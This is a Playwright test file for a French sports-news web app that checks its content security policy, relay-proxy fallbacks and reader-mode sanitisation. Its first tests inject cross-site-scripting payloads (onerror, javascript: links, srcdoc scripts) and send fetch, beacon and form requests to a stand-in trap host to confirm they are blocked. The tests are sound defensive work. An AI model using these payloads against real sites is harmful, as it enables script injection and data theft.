import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { test, expect, boot, homeReady } from '../support/fixtures.js';

// Phase 4b de l'audit (30 décembre 2026, constats F-04 et F-07). La politique de sécurité (balise <meta> d'index.html) n'exécute
// que les scripts de la page, reconnus à leur empreinte, et n'appelle que les adresses connues. Les relais gratuits ne servent
// qu'en dernier recours, jamais pour les données d'ESPN. Tous les autres tests vérifient aussi qu'aucun refus n'apparaît (fixtures.js).
const LIB = path.join(path.dirname(fileURLToPath(import.meta.url)), '..', 'fixtures', 'lib');
const WORKER = 'https://fansight-pwa.yancey15793.workers.dev/';
const RELAIS = /^https:\/\/(corsproxy\.io|api\.allorigins\.win|api\.codetabs\.com|cors\.eu\.org)\//;
const cors = (type, body) => ({ status: 200, headers: { 'content-type': type, 'access-control-allow-origin': '*' }, body });
const flux = (titre, lien) => `<?xml version="1.0"?><rss version="2.0"><channel><title>Flux</title>${[1, 2, 3].map(i => `<item><title>${titre} ${i}</title><link>${lien}${i}</link><pubDate>Thu, 17 Dec 2026 20:0${i}:00 GMT</pubDate></item>`).join('')}</channel></rss>`;
const synced = page => page.waitForFunction(() => D.newsAt > 0 && !D.syncing, null, { timeout: 30000 });

test.describe('la politique refuse', () => {
  test.use({ refus: true });

  test('du code glissé dans la page : aucune balise, aucun lien, aucun cadre ne l’exécute', async ({ page }) => {
    await boot(page);
    await page.evaluate(() => {
      window.__hit = []; const d = document.createElement('div'); d.id = 'piege'; document.body.appendChild(d);
      d.innerHTML = `<img src="x" onerror="__hit.push('onerror')"><button onclick="__hit.push('onclick')">b</button><a href="javascript:__hit.push('lien')">a</a><svg onload="__hit.push('svg')"></svg><iframe srcdoc="<script>parent.__hit.push('cadre')<\/script>"></iframe><details open ontoggle="__hit.push('details')"><summary>x</summary></details>`;
      const s = document.createElement('script'); s.textContent = "__hit.push('script')"; d.appendChild(s);
      d.querySelector('button').click(); d.querySelector('a').click();
      setTimeout(() => { try { new Function("__hit.push('Function')")(); } catch (e) { } }, 0); // hors de l'appel de Playwright, qui a le droit d'évaluer du code
      const t = document.createElement('script'); t.src = 'https://cdn.jsdelivr.net/npm/autre-paquet@1.0.0/x.js'; d.appendChild(t);
    });
    await page.waitForTimeout(600);
    expect(await page.evaluate(() => window.__hit)).toEqual([]);
  });

  test('une adresse qui n’est pas dans la liste : aucune requête ne part, ni appel, ni script, ni cadre', async ({ page }) => {
    await boot(page);
    const vu = []; await page.route(/piege\.test/, r => { vu.push(r.request().resourceType() + ' ' + r.request().url()); return r.abort(); }); // seules les requêtes que la politique laisse partir arrivent ici
    const r = await page.evaluate(async () => {
      const essai = async f => { try { await f(); return 'passé'; } catch (e) { return 'refusé'; } };
      const el = (t, o) => new Promise(ok => { const e = Object.assign(document.createElement(t), o); e.onload = () => ok('passé'); e.onerror = () => ok('refusé'); document.body.appendChild(e); setTimeout(() => ok('rien'), 1500); });
      const b = document.createElement('base'); b.href = 'https://piege.test/'; document.head.prepend(b);
      const base = document.baseURI.startsWith('http://localhost'); b.remove();
      return { appel: await essai(() => fetch('https://piege.test/vol?x=1')), balise: navigator.sendBeacon ? await essai(() => { navigator.sendBeacon('https://piege.test/balise', 'x'); throw 0; }) : 'refusé', script: await el('script', { src: 'https://piege.test/x.js' }), base };
    });
    await page.evaluate(() => { const f = document.createElement('iframe'); f.src = 'https://piege.test/cadre'; document.body.appendChild(f); const q = document.createElement('form'); q.action = 'https://piege.test/form'; document.body.appendChild(q); q.submit(); });
    await page.waitForTimeout(600);
    expect(r).toEqual({ appel: 'refusé', balise: 'refusé', script: 'refusé', base: true });
    expect(vu, 'requêtes parties malgré la politique').toEqual([]); expect(page.url()).toMatch(/^http:\/\/localhost/);
  });
});

test('images et vidéos manquantes : chacune garde son repli, sans code dans les balises', async ({ page }) => {
  await boot(page); await synced(page);
  await page.route(/casse\.test/, r => r.abort());
  const r = await page.evaluate(async () => {
    const u = 'https://casse.test/', n = i => `<img src="${u}${i}.jpg" data-nid="n${i}"`, cherche = [];
    D.news.push(...[1, 2, 3, 4].map(i => ({ id: 'n' + i, title: 'Actu ' + i, link: 'https://www.lequipe.fr/casse' + i, date: now(), img: u + i + '.jpg', src: 'x', sid: 'x', sport: 'soccer' })));
    const vrai = ogQueue; ogQueue = l => cherche.push(...l.map(x => x.id)); // la recherche d'une autre photo
    const d = document.createElement('div'); document.body.appendChild(d);
    d.innerHTML = `<p id="q1">${logo(u + 'l.png', 'LIV')}</p><p id="q2">${face(u + 'f.png', 'Mohamed Salah')}</p><p id="q3"><img src="${u}r.png" data-er="rm"></p>
      <p id="q4" class="th">${n(1)} data-er="nth"></p><p id="q5">${n(2)} data-er="nno"></p><p id="q6">${n(3)} data-er="nhd"></p><p id="q7">${n(4)} data-er="nrm"></p>
      <div id="q8"><video src="${u}v.mp4" data-er="vid"></video><p hidden>La vidéo ne peut pas être lue ici.</p></div>`;
    await new Promise(f => setTimeout(f, 1500)); ogQueue = vrai;
    const q = i => d.querySelector('#q' + i);
    const o = { logo: q(1).textContent, visage: q(2).textContent, retiree: q(3).childElementCount, sansVignette: [q(4).className, q(4).childElementCount], cadreGris: [q(5).className, q(5).childElementCount], cachee: q(6).firstElementChild.style.display, actu: q(7).childElementCount, video: q(8).querySelector('p').hidden, cherche: cherche.sort() };
    d.remove(); return o;
  });
  expect(r).toEqual({ logo: 'LIV', visage: 'MS', retiree: 0, sansVignette: ['', 0], cadreGris: ['noim', 0], cachee: 'none', actu: 0, video: false, cherche: ['n1', 'n2', 'n3', 'n4'] });
  expect(await page.locator('[onerror],[onload],[onclick]').count(), 'code encore écrit dans une balise').toBe(0);
});

test('photo d’actu trop petite : mesurée une fois chargée, une meilleure est cherchée', async ({ page }) => {
  await boot(page); await synced(page);
  const r = await page.evaluate(async () => {
    const got = [], vrai = ogQueue; ogQueue = l => got.push(...l.map(x => x.id)); const cv = (w, h) => { const c = document.createElement('canvas'); c.width = w; c.height = h; return c.toDataURL(); };
    const d = document.createElement('div'); document.body.appendChild(d); const P = [['petite', cv(200, 100)], ['grande', cv(800, 400)]];
    P.forEach(([id, img]) => D.news.push({ id, title: id, link: 'https://www.lequipe.fr/' + id, date: now(), img, src: 'x', sid: 'x', sport: 'soccer' }));
    d.innerHTML = P.map(([id, u]) => `<img src="${u}" data-nid="${id}" data-ld data-er="nrm">`).join(''); await new Promise(f => setTimeout(f, 600)); ogQueue = vrai; d.remove(); return got;
  });
  expect(r).toEqual(['petite']);
});

test.describe('relais gratuits', () => {
  const guette = page => { const vu = []; page.on('request', r => { if (RELAIS.test(r.url())) vu.push(r.url()); }); return vu; };

  test('notre Worker répond : aucun relais n’est appelé, et l’ancien relais préféré est oublié', async ({ page }) => {
    const vu = guette(page); // le Worker rend un flux pour chaque média (les données figées n'en ont que quelques-uns)
    await page.route(u => u.href.startsWith(WORKER + '?url=') && !/espn\.com/.test(u.href), r => { const u = new URL(new URL(r.request().url()).searchParams.get('url')); return r.fulfill(cors('application/rss+xml', flux('Vu sur ' + u.hostname + u.pathname, u.origin + '/a' + u.pathname.length))); });
    await boot(page, { ls: { 'sifflet.proxy': 2 } }); await homeReady(page); await synced(page);
    expect(await page.evaluate(() => D.news.filter(n => !n.demo).length)).toBeGreaterThan(10);
    // Basket USA : le site refuse l'appel direct, le Worker le lit
    await page.route(u => u.href.startsWith(WORKER + '?url=' + encodeURIComponent('https://www.basketusa.com/feed/')), r => r.fulfill(cors('application/rss+xml', flux('Par le Worker', 'https://www.basketusa.com/w'))));
    expect(await page.evaluate(() => getText('https://www.basketusa.com/feed/').then(t => t.includes('Par le Worker 1')))).toBe(true);
    expect(vu).toEqual([]); expect(await page.evaluate(() => localStorage.getItem('sifflet.proxy'))).toBe(null);
  });

  test('Worker en panne : un flux passe par le premier relais qui répond, retenu sans rien garder sur l’appareil', async ({ page }) => {
    await boot(page); await homeReady(page); await synced(page);
    const vu = guette(page);
    await page.route(u => u.href.startsWith(WORKER), r => r.abort()); await page.route(RELAIS, r => /allorigins/.test(r.request().url()) ? r.fulfill(cors('application/rss+xml', flux('Par un relais', 'https://www.basketusa.com/r'))) : r.abort());
    const lit = () => page.evaluate(() => getText('https://www.basketusa.com/feed/').then(t => t.includes('Par un relais 1')));
    expect(await lit()).toBe(true); expect(vu.map(u => new URL(u).hostname)).toEqual(['corsproxy.io', 'api.allorigins.win']);
    vu.length = 0; expect(await lit()).toBe(true); expect(vu.map(u => new URL(u).hostname), 'celui qui a marché passe d’abord').toEqual(['api.allorigins.win']);
    expect(await page.evaluate(() => Object.keys(localStorage).filter(k => /proxy|relais/.test(k)))).toEqual([]);
  });

  test('données d’ESPN : ni scores, ni clubs, ni effectifs par un relais, même quand tout le reste est en panne', async ({ page }) => {
    await boot(page); await homeReady(page); await synced(page);
    const vu = guette(page);
    await page.route(u => u.href.startsWith(WORKER) || /site\.api\.espn\.com/.test(u.href), r => r.abort());
    await page.route(RELAIS, r => r.fulfill(cors('application/json', JSON.stringify({ events: [], sports: [], faux: 'x'.repeat(60) }))));
    const r = await page.evaluate(async () => { const o = []; for (const u of ['soccer/eng.1/scoreboard', 'soccer/eng.1/teams?limit=200', 'soccer/eng.1/teams/364', 'basketball/nba/summary?event=1']) { try { await getJSON('https://site.api.espn.com/apis/site/v2/sports/' + u); o.push('passé'); } catch (e) { o.push('refusé'); } } return o; });
    expect(r).toEqual(['refusé', 'refusé', 'refusé', 'refusé']); expect(vu).toEqual([]);
  });
});

test('lecteur : adresses relatives complétées, et un article ne peut pas porter les commandes de l’app', async ({ page }) => {
  await page.route('https://cdn.jsdelivr.net/npm/@mozilla/readability@0.5.0/Readability.js', r => r.fulfill(cors('application/javascript', fs.readFileSync(path.join(LIB, 'readability-0.5.0.js')))));
  await page.route('https://cdn.jsdelivr.net/npm/dompurify@3.1.6/dist/purify.min.js', r => r.fulfill(cors('application/javascript', fs.readFileSync(path.join(LIB, 'dompurify-3.1.6.min.js')))));
  await boot(page); await homeReady(page); await synced(page);
  const link = 'https://www.lequipe.fr/Football/Actualites/essai/1', para = 'Le match s’est joué sur un rythme élevé, avec deux équipes qui ont pressé haut dès les premières minutes et multiplié les occasions. ';
  const html = `<!doctype html><html><head><title>Article</title></head><body><article><h1>Titre</h1><p>${para.repeat(3)} <a href="/Football/autre" data-act="reset">un lien</a></p><figure><img src="/_medias/photo.jpg" srcset="/_medias/p1.jpg 400w, https://medias.lequipe.fr/p2.jpg 800w" data-er="alt" alt="x"></figure><figure><img data-src="../suite.jpg" alt="y"></figure>${Array.from({ length: 5 }, () => `<p>${para.repeat(3)}</p>`).join('')}</article></body></html>`;
  await page.route(u => u.href.startsWith(WORKER + '?url=' + encodeURIComponent(link)), r => r.fulfill(cors('text/html; charset=utf-8', html)));
  await page.route(/^https:\/\/(www|medias)\.lequipe\.fr\/.*\.jpg/, r => r.fulfill({ status: 200, contentType: 'image/svg+xml', body: '<svg xmlns="http://www.w3.org/2000/svg" width="800" height="400"/>' }));
  await page.evaluate(link => { D.news.unshift({ id: 'essai', title: 'Essai', link, date: now(), desc: 'x', img: '', src: 'L’Équipe', sid: 'x', sport: 'soccer' }); openReader('essai'); }, link);
  await expect(page.locator('#r-body')).toContainText('affiché en mode lecture', { timeout: 15000 });
  const r = await page.locator('#r-body').evaluate(b => ({ a: b.querySelector('a').getAttribute('href'), img: [...b.querySelectorAll('img')].map(i => i.getAttribute('src')), set: b.querySelector('img').getAttribute('srcset'), data: b.querySelectorAll('[data-act],[data-er],[data-src]').length }));
  expect(r).toEqual({ a: 'https://www.lequipe.fr/Football/autre', img: ['https://www.lequipe.fr/_medias/photo.jpg', 'https://www.lequipe.fr/Football/Actualites/suite.jpg'], set: 'https://www.lequipe.fr/_medias/p1.jpg 400w, https://medias.lequipe.fr/p2.jpg 800w', data: 0 });
});
